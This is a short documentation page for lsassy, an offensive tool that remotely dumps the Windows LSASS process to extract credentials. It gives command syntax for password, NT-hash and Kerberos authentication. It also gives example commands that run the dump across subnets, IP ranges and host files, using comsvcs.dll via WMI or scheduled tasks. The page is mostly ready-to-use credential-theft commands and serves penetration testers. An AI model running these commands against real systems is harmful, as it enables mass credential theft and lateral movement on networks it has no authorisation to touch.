# Basic Usage

**lsassy** works out of the box on multiple targets (IP(s), range(s), CIDR(s), hostname(s), FQDN(s), file(s) containing a list of targets)

```bash
lsassy [-d domain] -u user -p password targets
lsassy [-d domain] -u user -H [LM:]NT targets
```

By default, lsassy will try to dump lsass remotely using `comsvcs.dll` method, either via WMI or via a remote scheduled task.

## Kerberos

**lsassy** can authenticate with Kerberos. It requires a valid TGT in `KRB5CCNAME` environment variable. See [advanced usage](../Lsassy-Advanced-Usage#kerberos) for more details.

```bash
lsassy -k targets
```

## Examples

```bash
 lsassy -d adsec.local -u pixis -p p4ssw0rd 192.168.1.0/24
 lsassy -d adsec.local -u pixis -p p4ssw0rd 192.168.1.1-10
 lsassy -d adsec.local -u pixis -p p4ssw0rd hosts.txt
 lsassy -d adsec.local -u pixis -p p4ssw0rd 192.168.1.1-192.168.1.10
```